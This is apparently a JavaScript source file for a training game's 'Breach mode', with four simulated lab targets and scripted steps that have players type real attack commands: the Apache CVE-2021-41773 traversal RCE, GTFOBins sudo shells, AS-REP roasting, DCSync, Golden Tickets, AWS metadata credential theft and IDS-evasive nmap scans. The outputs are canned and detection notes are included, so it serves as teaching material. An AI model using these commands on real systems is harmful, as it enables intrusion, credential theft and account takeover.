// Breach mode: root a machine step by step. You write each command yourself to meet an
// objective (with a cheat-sheet of the command shape to jog your memory), interspersed with short
// exercises (read-the-output, multiple-choice, order-the-steps). A DETECTION meter rises
// with every command — the SOC scores the flags you actually used, so how loud or evasive
// you are is your call. Hit 100 and you are caught.

const BREACH = [
  { id:'edge', name:'EDGE-01', secs:80,
    intro:"An internet-facing box. NOVA: \"Chain it cleanly — map it, find the web flaw, land a shell, then climb to root. Every command you run pushes you deeper, but their IDS is watching. Beat the detection clock.\"",
    phases:['RECON', 'FOOTHOLD', 'PRIVESC', 'ROOT'],
    steps:[
      { phase:0, kind:'input', say:'Map the edge box — find every open port. How loud you go is up to you.',
        objective:'Scan all 65535 TCP ports on 10.10.10.5. Your flags decide the noise: --min-rate is fast but loud; -T2 -f --scan-delay stay under the IDS.',
        hint:'nmap -p- [-sS] [--min-rate 5000 | -T2 -f --scan-delay 1s] -n -Pn <target>',
        accept:/^(sudo\s+)?nmap\b.*-p-(\s|$|\b).*10\.10\.10\.5\b/i,
        reject:'Not there yet — you need nmap with -p- (all ports) against 10.10.10.5.',
        example:'sudo nmap -p- -sS --min-rate 5000 -n -Pn 10.10.10.5',
        out:'Discovered open port 22/tcp on 10.10.10.5\nDiscovered open port 80/tcp on 10.10.10.5\nDiscovered open port 443/tcp on 10.10.10.5\nNmap done: 1 host up, 3 open ports' },
      { phase:0, kind:'input', say:'Now fingerprint only the open ports — versions and default scripts.',
        objective:'Fingerprint ports 22, 80 and 443 on 10.10.10.5 — service versions and default scripts.',
        hint:'nmap -sCV -p <ports> <target>   (-sC default scripts, -sV versions)',
        accept:/^(sudo\s+)?nmap\b(?=.*-s\w*[CV]).*10\.10\.10\.5\b/i,
        reject:'Use nmap with -sC/-sV (or -sCV) and a port list against 10.10.10.5.',
        example:'sudo nmap -sCV -p 22,80,443 10.10.10.5',
        out:'22/tcp  open  ssh    OpenSSH 8.2\n80/tcp  open  http   Apache httpd 2.4.49\n443/tcp open  ssl    nginx 1.18' },
      { phase:0, kind:'read', say:'Read the scan. Which service is the obvious way in?',
        out:'22/tcp  OpenSSH 8.2\n80/tcp  Apache httpd 2.4.49\n443/tcp nginx 1.18',
        q:'Which service looks exploitable?', choices:['Apache 2.4.49 (80)', 'OpenSSH 8.2 (22)', 'nginx 1.18 (443)'], answer:0 },
      { phase:0, kind:'quiz', say:'Apache 2.4.49 rings a bell. What is the flaw?',
        q:'Apache 2.4.49 — which vulnerability fits?',
        choices:['Path traversal → RCE (CVE-2021-41773)', 'EternalBlue (MS17-010)', 'Shellshock (CVE-2014-6271)'], answer:0 },
      { phase:1, kind:'order', say:'Before you dive in, fix the plan in your head.',
        q:'Order the kill chain you will follow:', items:['Recon', 'Foothold', 'PrivEsc', 'Root'] },
      { phase:1, kind:'input', say:'Exploit the traversal to run a command — foothold.',
        objective:'Abuse the Apache 2.4.49 path traversal (CVE-2021-41773) to run id via /cgi-bin on 10.10.10.5.',
        hint:'curl --data "echo;<cmd>" "http://<target>/cgi-bin/.%2e/.%2e/.%2e/bin/sh"',
        accept:/^curl\b(?=.*cgi-bin)(?=.*(%2e|\.\.))(?=.*\bid\b).*10\.10\.10\.5/i,
        reject:'You want curl hitting /cgi-bin on 10.10.10.5 with a %2e traversal that runs id.',
        example:'curl --data "echo;id" "http://10.10.10.5/cgi-bin/.%2e/.%2e/.%2e/bin/sh"',
        out:'uid=33(www-data) gid=33(www-data) groups=33(www-data)' },
      { phase:2, kind:'input', say:'You are www-data. Enumerate what sudo allows.',
        objective:'List the commands the current user may run under sudo.',
        hint:'sudo -l',
        accept:/^sudo -l$/,
        reject:'Just: sudo -l',
        example:'sudo -l',
        out:'User www-data may run the following commands:\n    (root) NOPASSWD: /usr/bin/vim' },
      { phase:2, kind:'read', say:'That sudo entry is a GTFOBins binary.',
        out:'User www-data may run:\n  (root) NOPASSWD: /usr/bin/vim',
        q:'Which binary do you abuse for a root shell?', choices:['vim', 'ls', 'cat'], answer:0 },
      { phase:3, kind:'input', say:'Cash in the GTFOBins shell — own it.',
        objective:'Abuse the NOPASSWD sudo vim to spawn a root shell (GTFOBins).',
        hint:'sudo vim -c \':!/bin/sh\'',
        accept:/^sudo vim .*:?!\/bin\/(sh|bash)/,
        reject:'GTFOBins vim: sudo vim -c \':!/bin/sh\'',
        example:'sudo vim -c ":!/bin/sh"',
        out:'# id\nuid=0(root) gid=0(root)\n# cat /root/root.txt\nFLAG{edge01_rooted}' },
    ] },
  { id:'dc', name:'DC-01', secs:95,
    intro:"The domain controller. NOVA: \"No creds to start — roast a weak account, crack it, then replicate the whole domain and forge your way to Administrator. This is the loud one; move fast.\"",
    phases:['RECON', 'CREDS', 'ESCALATE', 'DOMAIN'],
    steps:[
      { phase:0, kind:'input', say:'Probe SMB on the DC.',
        objective:'Probe SMB on 10.10.10.10 — OS, domain and signing.',
        hint:'nxc smb <target>   (netexec; crackmapexec/cme also work)',
        accept:/^(nxc|netexec|crackmapexec|cme) smb .*10\.10\.10\.10/i,
        reject:'Use nxc (or crackmapexec) smb against 10.10.10.10.',
        example:'nxc smb 10.10.10.10',
        out:'SMB  10.10.10.10  445  DC01  [*] Windows Server 2019 (domain:corp.local) (signing:True)' },
      { phase:0, kind:'quiz', say:'You have no credentials yet.',
        q:'Which Kerberos attack needs NO credentials?',
        choices:['AS-REP roasting', 'Kerberoasting', 'DCSync'], answer:0 },
      { phase:1, kind:'input', say:'AS-REP roast the accounts without pre-auth.',
        objective:'AS-REP roast the corp.local accounts that have no Kerberos pre-auth — no credentials needed.',
        hint:'impacket-GetNPUsers -dc-ip <ip> <domain>/ -usersfile <file> -no-pass',
        accept:/GetNPUsers\b(?=.*corp\.local)(?=.*no-pass)/i,
        reject:'Use GetNPUsers against corp.local with -no-pass.',
        example:'impacket-GetNPUsers -dc-ip 10.10.10.10 corp.local/ -usersfile users.txt -no-pass',
        out:'$krb5asrep$23$svc_legacy@CORP.LOCAL:a1b2...c3d4' },
      { phase:1, kind:'input', say:'Crack the roasted hash offline.',
        objective:'Crack the AS-REP hash offline — hashcat mode 18200 — with a wordlist.',
        hint:'hashcat -m 18200 <hashfile> <wordlist>',
        accept:/^hashcat\b.*-m ?18200/i,
        reject:'hashcat with -m 18200 and a wordlist.',
        example:'hashcat -m 18200 asrep.txt rockyou.txt',
        out:'$krb5asrep$23$svc_legacy@CORP.LOCAL:...:Summer2026\nSession..: Recovered 1/1' },
      { phase:2, kind:'order', say:'Line up the takeover.',
        q:'Order the domain takeover:', items:['AS-REP roast', 'Crack hash', 'DCSync', 'Golden Ticket'] },
      { phase:2, kind:'input', say:'Replicate the domain with the cracked creds.',
        objective:'DCSync the domain with the cracked creds — dump the krbtgt and Administrator hashes.',
        hint:'impacket-secretsdump -just-dc <domain>/<user>:<pass>@<dc-ip>',
        accept:/secretsdump\b.*-just-dc\b.*@10\.10\.10\.10/i,
        reject:'secretsdump -just-dc against corp.local/svc_legacy@10.10.10.10.',
        example:'impacket-secretsdump -just-dc corp.local/svc_legacy:Summer2026@10.10.10.10',
        out:'krbtgt:502:aad3b...:1a59bd44fe5becc...:::\nAdministrator:500:aad3b...:8846f7...:::' },
      { phase:2, kind:'read', say:'Read the dump — what feeds a Golden Ticket?',
        out:'krbtgt:502:aad3b435b51404eeaad3b435b51404ee:1a59bd44fe5becc...:::',
        q:'What do you need for the Golden Ticket?', choices:['the krbtgt NT hash', 'the Administrator RID', 'the machine account'], answer:0 },
      { phase:3, kind:'input', say:'Forge the Golden Ticket as Administrator — domain owned.',
        objective:'Forge a Golden Ticket as Administrator from the krbtgt NT hash and the domain SID.',
        hint:'impacket-ticketer -nthash <krbtgt-hash> -domain-sid <sid> -domain <domain> Administrator',
        accept:/ticketer\b(?=.*-nthash)(?=.*-domain)(?=.*Administrator)/i,
        reject:'ticketer -nthash <hash> -domain-sid <sid> -domain corp.local Administrator.',
        example:'impacket-ticketer -nthash 1a59bd44fe5becc -domain-sid S-1-5-21-1-2-3 -domain corp.local Administrator',
        out:'[*] Saving ticket in Administrator.ccache\n[+] DOMAIN OWNED\nFLAG{corp_domain_admin}' },
    ] },
  { id:'cloud', name:'CLOUD-NET', secs:90,
    intro:"Their AWS account via a leaky app. NOVA: \"Find whose keys you have, loot an open bucket, steal the instance role from the metadata service, then assume your way up to admin. Every call is logged — beat the detection clock.\"",
    phases:['RECON', 'LOOT', 'CREDS', 'ESCALATE'],
    steps:[
      { phase:0, kind:'input', say:'Whose AWS keys did the app leak?',
        objective:'Find out which AWS identity the leaked keys belong to.',
        hint:'aws sts get-caller-identity',
        accept:/aws sts get-caller-identity/i,
        reject:'aws sts get-caller-identity',
        example:'aws sts get-caller-identity',
        out:'{\n  "Account": "123456789012",\n  "Arn": "arn:aws:iam::123456789012:user/web-dev"\n}' },
      { phase:0, kind:'quiz', say:'You are a low-priv user. Where do EC2 role creds come from?',
        q:'An app on EC2 — where do its role credentials live?',
        choices:['The instance metadata service (169.254.169.254)', 'In /etc/shadow', 'The Windows registry'], answer:0 },
      { phase:1, kind:'input', say:'List the public bucket the app referenced.',
        objective:'List the public corp-web-backups S3 bucket (no credentials).',
        hint:'aws s3 ls s3://<bucket> --no-sign-request',
        accept:/aws s3 ls .*corp-web-backups/i,
        reject:'aws s3 ls s3://corp-web-backups --no-sign-request',
        example:'aws s3 ls s3://corp-web-backups --no-sign-request',
        out:'2026-10-02  4.2 MiB  db-dump.sql\n2026-10-02  512 B    .env' },
      { phase:1, kind:'read', say:'The app has SSRF. Read what matters from the metadata service.',
        out:'/latest/meta-data/\n  iam/\n  hostname\n  public-ipv4',
        q:'Which path leads to the instance role credentials?', choices:['iam/security-credentials/', 'hostname', 'public-ipv4'], answer:0 },
      { phase:2, kind:'input', say:'Steal the instance role credentials via IMDS.',
        objective:'Read the EC2 instance-role credentials from the metadata service (169.254.169.254) via the app SSRF.',
        hint:'curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>',
        accept:/curl .*169\.254\.169\.254.*security-credentials/i,
        reject:'curl the IMDS path 169.254.169.254/.../iam/security-credentials/web-role.',
        example:'curl http://169.254.169.254/latest/meta-data/iam/security-credentials/web-role',
        out:'{\n  "AccessKeyId": "ASIA...",\n  "SecretAccessKey": "...",\n  "Token": "..."\n}' },
      { phase:2, kind:'order', say:'Plan the escalation.',
        q:'Order the cloud takeover:', items:['Enumerate IAM', 'Assume role', 'Admin access'] },
      { phase:2, kind:'input', say:'The role can assume a far stronger one. Check IAM first.',
        objective:'Enumerate the policies attached to web-role.',
        hint:'aws iam list-attached-role-policies --role-name <role>',
        accept:/aws iam list-attached-role-policies.*web-role/i,
        reject:'aws iam list-attached-role-policies --role-name web-role',
        example:'aws iam list-attached-role-policies --role-name web-role',
        out:'AttachedPolicies:\n- PolicyName: allow-assume-admin\n  (web-role may sts:AssumeRole the admin role)' },
      { phase:3, kind:'input', say:'Assume the admin role — account owned.',
        objective:'Assume the admin role via STS to take over the account.',
        hint:'aws sts assume-role --role-arn <arn> --role-session-name <name>',
        accept:/aws sts assume-role .*role\/admin/i,
        reject:'aws sts assume-role --role-arn arn:aws:iam::123456789012:role/admin --role-session-name pwn',
        example:'aws sts assume-role --role-arn arn:aws:iam::123456789012:role/admin --role-session-name pwn',
        out:'{\n  "Credentials": { "AccessKeyId": "ASIA...", "SessionToken": "..." }\n}\n[+] ACCOUNT OWNED · FLAG{aws_account_admin}' },
    ] },
  { id:'legacy', name:'LEGACY-SRV', secs:80,
    intro:"A forgotten Linux server. NOVA: \"Old software, lazy admin. Scan it, slip in through the anonymous share, read the creds, then ride a sudo misconfig to root. Textbook — but the clock is the catch.\"",
    phases:['RECON', 'FOOTHOLD', 'PRIVESC', 'ROOT'],
    steps:[
      { phase:0, kind:'input', say:'Scan the box — every port. How loud you go is up to you.',
        objective:'Scan all 65535 TCP ports on 10.10.10.7. Your flags decide the noise: --min-rate is fast but loud; -T2 -f --scan-delay stay under the IDS.',
        hint:'nmap -p- [-sS] [--min-rate 5000 | -T2 -f --scan-delay 1s] -n -Pn <target>',
        accept:/^(sudo\s+)?nmap\b.*-p-(\s|$|\b).*10\.10\.10\.7\b/i,
        reject:'Not there yet — you need nmap with -p- (all ports) against 10.10.10.7.',
        example:'sudo nmap -p- -sS --min-rate 5000 -n -Pn 10.10.10.7',
        out:'Discovered open port 21/tcp on 10.10.10.7\nDiscovered open port 22/tcp on 10.10.10.7\nDiscovered open port 445/tcp on 10.10.10.7\nNmap done: 1 host up, 3 open ports' },
      { phase:0, kind:'input', say:'Fingerprint the open ports.',
        objective:'Fingerprint ports 21, 22 and 445 on 10.10.10.7 — versions and default scripts.',
        hint:'nmap -sCV -p <ports> <target>',
        accept:/^(sudo\s+)?nmap\b(?=.*-s\w*[CV]).*10\.10\.10\.7\b/i,
        reject:'Use nmap with -sC/-sV (or -sCV) and a port list against 10.10.10.7.',
        example:'sudo nmap -sCV -p 21,22,445 10.10.10.7',
        out:'21/tcp  open  ftp     vsftpd 3.0.3\n22/tcp  open  ssh     OpenSSH 7.6\n445/tcp open  smb     Samba 4.7' },
      { phase:0, kind:'read', say:'Two ways in look soft. Pick the quickest recon win.',
        out:'21/tcp ftp  vsftpd 3.0.3\n445/tcp smb  Samba 4.7 (null sessions?)',
        q:'Where do you look first for exposed files?', choices:['An anonymous SMB/FTP share', 'A kernel exploit', 'Phishing the admin'], answer:0 },
      { phase:1, kind:'input', say:'List the SMB shares with a null session.',
        objective:'List the SMB shares on 10.10.10.7 using a null (no-password) session.',
        hint:'smbclient -L //<target>/ -N   (-N = no password)',
        accept:/^smbclient\b(?=.*-L)(?=.*10\.10\.10\.7)(?=.*-N)/i,
        reject:'smbclient -L //10.10.10.7/ -N',
        example:'smbclient -L //10.10.10.7/ -N',
        out:'Sharename   Type   Comment\nbackups     Disk   (anonymous!)\nIPC$        IPC' },
      { phase:1, kind:'input', say:'The backups share held a config. Decode the creds in it.',
        objective:'Decode the base64 string Ym9iOkZhbGwyMDI2IQ== found in the backups share.',
        hint:'echo <b64> | base64 -d',
        accept:/base64 (-d|--decode)/i,
        reject:'echo Ym9iOkZhbGwyMDI2IQ== | base64 -d',
        example:'echo Ym9iOkZhbGwyMDI2IQ== | base64 -d',
        out:'bob:Fall2026!' },
      { phase:2, kind:'input', say:'SSH in as bob and check sudo rights.',
        objective:'As bob, list the commands you may run under sudo.',
        hint:'sudo -l',
        accept:/^sudo -l$/,
        reject:'Just: sudo -l',
        example:'sudo -l',
        out:'User bob may run the following commands:\n    (root) NOPASSWD: /usr/bin/find' },
      { phase:2, kind:'quiz', say:'sudo lets you run find as root.',
        q:'How does find become a root shell?',
        choices:['find . -exec /bin/sh \\; (GTFOBins)', 'find --root', 'find -sudo'], answer:0 },
      { phase:3, kind:'input', say:'Abuse sudo find for a root shell.',
        objective:'Abuse the NOPASSWD sudo find to spawn a root shell (GTFOBins).',
        hint:'sudo find <dir> -exec /bin/sh \\; -quit',
        accept:/^sudo find .*-exec \/bin\/(sh|bash)/,
        reject:'GTFOBins find: sudo find . -exec /bin/sh \\; -quit',
        example:'sudo find . -exec /bin/sh \\; -quit',
        out:'# id\nuid=0(root) gid=0(root)\n# cat /root/root.txt\nFLAG{legacy_srv_rooted}' },
    ] },
];
const brcUnlocked = () => true; // all targets available from the start
const brcShuffle = a => { a = a.slice(); for (let i = a.length - 1; i > 0; i--) { const j = Math.floor(Math.random() * (i + 1)); [a[i], a[j]] = [a[j], a[i]]; } return a; };

let Bx = null; // the running breach, or null

// How noisy a command is, and how the SOC would notice it. Keyed by what the command does,
// so the same action (a scan, a sudo shell) reads the same everywhere.
function socFor(code) {
  const c = code;
  if (/nmap .*(-T[012]\b|--scan-delay|-f\b)/.test(c)) return { n:8, s:'Slow timing (-T2), a scan-delay and fragmented packets (-f) keep you under the IDS rate thresholds — far quieter than a rushed sweep, at the cost of a much longer scan.' };
  if (/nmap .*--min-rate/.test(c)) return { n:24, s:'A full -p- SYN sweep at --min-rate 5000 is about as loud as recon gets — thousands of SYNs a second trip the IDS port-scan signature and the firewall connection-rate limit the moment it starts.' };
  if (/nmap .*-p-/.test(c)) return { n:16, s:'A full -p- scan at default timing is quieter than a --min-rate rush, but still thousands of probes — enough for the IDS to flag a port scan from your source.' };
  if (/nmap .*-s[CV]/.test(c)) return { n:12, s:'The targeted -sCV scan only touches the open ports, so it is quieter than the sweep — but its version probes and NSE default scripts still land in the service logs and can match IDS rules.' };
  if (/cgi-bin.*bin\/sh|\.%2e/.test(c)) return { n:20, s:'The %2e traversal and /bin/sh in the URL hit the WAF and the web access log — a path-traversal / RCE signature (CVE-2021-41773).' };
  if (/^sudo -l$/.test(c)) return { n:6, s:'Quiet, but sudo still records the attempt in auth.log / journald — a burst of sudo -l from a new user is mildly suspicious.' };
  if (/^sudo (vim|find)/.test(c)) return { n:14, s:'sudo launching a program that spawns /bin/sh is a classic GTFOBins chain — auditd / EDR flags the shell spawned under sudo.' };
  if (/^(nxc smb|smbclient -L)/.test(c)) return { n:9, s:'A null / anonymous SMB session is logged as a guest or anonymous logon (event 4625) in the server security log.' };
  if (/GetNPUsers/.test(c)) return { n:16, s:'AS-REP requests for accounts with no pre-auth generate Kerberos event 4768 for odd users — a textbook roasting signature.' };
  if (/^(hashcat|echo .*base64 -d)/.test(c) || /\| base64 -d/.test(c)) return { n:0, s:'This runs entirely on your own box — no packets to the target, nothing logged. Cracking and decoding are invisible.' };
  if (/secretsdump -just-dc/.test(c)) return { n:28, s:'DCSync replicates over DRSUAPI from a non-DC host — event 4662 with the replication GUID is a high-fidelity DCSync alert.' };
  if (/ticketer/.test(c)) return { n:8, s:'Forging the ticket is offline and silent — but USING a Golden Ticket later trips anomalies (odd ticket lifetimes, no prior 4768).' };
  if (/get-caller-identity/.test(c)) return { n:4, s:'A benign identity check — but it still lands in CloudTrail (GetCallerIdentity); GuardDuty notes it from a new IP or user-agent.' };
  if (/s3 ls/.test(c)) return { n:8, s:'Anonymous S3 access is recorded in CloudTrail data events / S3 access logs — mass listing can trip a GuardDuty S3 finding.' };
  if (/169\.254\.169\.254/.test(c)) return { n:18, s:'Reading instance-role creds from the metadata service is a top GuardDuty finding (InstanceCredentialExfiltration) once the keys are used off-box.' };
  if (/iam list-/.test(c)) return { n:6, s:'IAM enumeration is quiet but fully in CloudTrail — a burst of iam:List* from one principal is an enumeration signature.' };
  if (/assume-role/.test(c)) return { n:20, s:'AssumeRole to a privileged role is a CloudTrail AssumeRole event — escalation detections key on a dev principal jumping to an admin role.' };
  return { n:8, s:'An ordinary command — modest noise in the target logs.' };
}

function showBreach() {
  stopBreach(); stopBattle(); stopEscape(); view('breach');
  $('brc-room').hidden = true; $('brc-select').hidden = false; $('brc-ov').hidden = true;
  $('brc-targets').replaceChildren(...BREACH.map((t, i) => {
    const card = document.createElement('article'), open = brcUnlocked(i), done = !!(S.breached && S.breached[t.id]);
    card.className = 'card room' + (open ? '' : ' locked');
    card.innerHTML = `<h3></h3><p class="lvl"></p><p class="rbrief"></p><p class="keys"></p>`;
    const [h, meta, brief, foot] = card.querySelectorAll('h3, p');
    h.textContent = t.name;
    meta.textContent = `${t.steps.length} steps · ${t.phases.length} phases · SOC-rated`;
    brief.textContent = open ? t.intro : `Locked: breach ${BREACH[i - 1].name} first.`;
    foot.textContent = done ? '✔ rooted' : (open ? 'target' : '');
    const b = btn(open ? (done ? 'Re-run' : 'Breach') : 'Locked', () => startBreach(t), 'pri');
    b.disabled = !open; card.append(b);
    return card;
  }));
}

function startBreach(t) {
  stopBreach(); view('breach');
  Bx = { t, idx:0, trace:0, state:'run', last:performance.now(), fails:0, pick:[] };
  $('brc-ava').innerHTML = NOVA_IMG; $('brc-soc').textContent = ''; $('brc-soc').className = ''; $('brc-out').textContent = '';
  $('brc-select').hidden = true; $('brc-room').hidden = false; $('brc-ov').hidden = true;
  $('v-breach').scrollIntoView();
  $('brc-name').textContent = '⌖ BREACH · ' + t.name;
  drawPhases();
  renderStep();
  Bx.timer = requestAnimationFrame(brcTick);
}
function stopBreach() { if (Bx) { cancelAnimationFrame(Bx.timer); Bx = null; } }

const brcStep = () => Bx.t.steps[Bx.idx];

function drawPhases() {
  const cur = brcStep().phase;
  $('brc-phases').replaceChildren(...Bx.t.phases.map((name, i) => {
    const s = document.createElement('span');
    s.className = 'brc-phase' + (i < cur ? ' done' : i === cur ? ' now' : '');
    s.textContent = (i < cur ? '✓ ' : '') + name;
    return s;
  }));
}

// Detection is driven by the commands you run (not a clock): each adds its own noise.
function drawTrace() {
  const f = Math.min(100, Bx.trace) / 100;
  $('brc-trace-i').style.width = f * 100 + '%';
  $('brc-trace-i').style.background = `hsl(${(1 - f) * 130} 85% 55%)`;
  $('brc-trace-t').textContent = Math.floor(Bx.trace) + '%';
  $('brc-room').classList.toggle('panic', Bx.trace >= 70);
}
function addNoise(n, why) {
  Bx.trace = Math.min(100, Bx.trace + n);
  if (why) { // the SOC view lives in its own panel, not mixed into the terminal output
    const soc = $('brc-soc');
    soc.className = n === 0 ? 'quiet' : n >= 18 ? 'loud' : '';
    soc.innerHTML = `<b>${n === 0 ? '✓ SOC · silent' : '⚠ SOC · detection +' + n}</b><span></span>`;
    soc.querySelector('span').textContent = why;
  }
  drawTrace();
  if (Bx.trace >= 100) return endBreach(false);
}
function brcTick(now) {
  if (!Bx || Bx.state !== 'run') return;
  Bx.last = now; drawTrace();
  Bx.timer = requestAnimationFrame(brcTick);
}

function brcSay(t) { $('brc-brief').textContent = t; }
function brcPenalize(n) { Bx.fails++; addNoise(n); }

function stepDone() {
  if (!Bx || Bx.state !== 'run') return; // you left, or a noisy command may have already got you caught
  Bx.idx++;
  if (Bx.idx >= Bx.t.steps.length) return endBreach(true);
  Bx.pick = [];
  drawPhases();
  renderStep();
}

// ---- render the current exercise into #brc-stage ----
function renderStep() {
  const step = brcStep();
  brcSay(step.say || '');
  const stage = $('brc-stage'); stage.replaceChildren();
  stage.dataset.kind = step.kind;
  if (step.kind === 'input') return renderInput(step, stage);
  if (step.kind === 'order') return renderOrder(step, stage);
  return renderChoice(step, stage); // quiz + read
}

// A free-entry step: you write the command yourself to meet an objective. Any command that
// matches step.accept runs, and the SOC scores the flags you actually typed — so how loud
// or evasive you are is your decision, not a menu pick.
// A free-entry step: you write the command yourself to meet an objective. Any command that
// matches step.accept runs, and the SOC scores the flags you actually typed — so how loud
// or evasive you are is your own decision. The cheat-sheet (step.hint) shows the command
// shape to jog your memory, but you still type the real line.
function renderInput(step, stage) {
  stage.append(brcEl('p', 'brc-q', step.objective));
  if (step.hint) stage.append(brcEl('p', 'brc-hint', step.hint));
  const inp = document.createElement('input');
  inp.id = 'brc-cmd'; inp.className = 'brc-cmd'; inp.type = 'text';
  inp.autocomplete = 'off'; inp.autocapitalize = 'off'; inp.setAttribute('autocorrect', 'off'); inp.spellcheck = false; inp.setAttribute('aria-label', 'command');
  inp.placeholder = 'type the command, then Enter';
  const msg = brcEl('p', 'keys', 'Write the command and press Enter — the SOC scores the flags you actually use.');
  msg.id = 'brc-cmd-msg';
  const run = () => {
    const v = inp.value.trim();
    if (!step.accept.test(v)) { msg.textContent = step.reject || 'That does not meet the objective yet — check the structure above and try again.'; return; }
    brcOut('$ ' + v.split('\n')[0]);
    brcOut(step.out);
    const soc = socFor(v); addNoise(soc.n, soc.s);   // the SOC reacts to what you really typed
    stepDone();
  };
  inp.addEventListener('keydown', e => { if (e.key === 'Enter') { e.preventDefault(); run(); } });
  stage.append(inp, msg);
  focusInput(inp);
}

function brcEl(tag, cls, text) { const e = document.createElement(tag); if (cls) e.className = cls; if (text != null) e.textContent = text; return e; }

function renderChoice(step, stage) {
  if (step.kind === 'read') { const pre = brcEl('pre', 'code'); pre.textContent = step.out; stage.append(pre); }
  stage.append(brcEl('p', 'brc-q', step.q));
  const box = brcEl('div', 'brc-choices');
  step.choices.forEach((c, i) => {
    const b = btn(c, () => {
      if (box.inert) return; // already answered: a double tap must not skip a step
      if (i === step.answer) { b.classList.add('right'); box.inert = true; brcOut('[+] ' + c); setTimeout(stepDone, 350); }
      else { b.classList.add('wrong'); b.disabled = true; brcPenalize(8); }
    });
    box.append(b);
  });
  stage.append(box);
}

function renderOrder(step, stage) {
  stage.append(brcEl('p', 'brc-q', step.q));
  const chosen = brcEl('p', 'brc-order'); chosen.id = 'brc-order'; stage.append(chosen);
  const box = brcEl('div', 'brc-choices');
  const pool = brcShuffle(step.items);
  const refresh = () => { chosen.textContent = Bx.pick.length ? Bx.pick.join('  →  ') : '(click the steps in order)'; };
  pool.forEach(label => {
    const b = btn(label, () => {
      if (b.disabled) return;
      b.disabled = true; b.classList.add('picked'); Bx.pick.push(label); refresh();
      if (Bx.pick.length === step.items.length) {
        if (Bx.pick.join('|') === step.items.join('|')) { brcOut('[+] ' + Bx.pick.join(' → ')); setTimeout(stepDone, 400); }
        else { brcPenalize(8); Bx.pick = []; [...box.children].forEach(x => { x.disabled = false; x.classList.remove('picked'); }); refresh(); brcOut('[-] Wrong order — reset.'); }
      }
    });
    box.append(b);
  });
  stage.append(box);
  refresh();
}

function brcOut(t) { const o = $('brc-out'); o.textContent += t + '\n'; o.scrollTop = o.scrollHeight; }

function endBreach(won) {
  Bx.state = 'over'; cancelAnimationFrame(Bx.timer);
  const t = Bx.t, i = BREACH.indexOf(t), next = BREACH[i + 1];
  if (won) {
    S.breached = S.breached || {};
    const first = !S.breached[t.id]; S.breached[t.id] = 1;
    if (first) { S.xp += 80 * (i + 1); } save(); stats();
  }
  $('brc-ov').hidden = false; $('brc-ov').className = 'overlay ' + (won ? 'win' : 'lose');
  $('brc-ov-title').textContent = won ? 'SYSTEM OWNED' : 'DETECTED';
  $('brc-ov-jp').textContent = won ? '侵入成功' : '発見';
  $('brc-ov-sub').textContent = won
    ? `${t.name} rooted · detection ${Math.floor(Bx.trace)}% · ${Bx.fails} slips` + (next && brcUnlocked(i + 1) === false ? ` · ${next.name} unlocked!` : '')
    : `The IDS caught you on ${t.name} at step ${Bx.idx + 1}/${t.steps.length}. Move faster.`;
  const btns = [btn(won ? 'Targets' : 'Try again', won ? showBreach : () => startBreach(t), 'pri'), btn('Leave', showBreach)];
  $('brc-ov-btns').replaceChildren(...btns);
  $('brc-ov-btns').firstChild.focus();
}

function initBreach() {
  // Clicking the terminal area refocuses the command input.
  $('v-breach').addEventListener('pointerup', e => { if (!e.target.closest('button') && Bx && Bx.state === 'run' && brcStep().kind === 'input') $('brc-cmd') && focusInput($('brc-cmd')); });
}
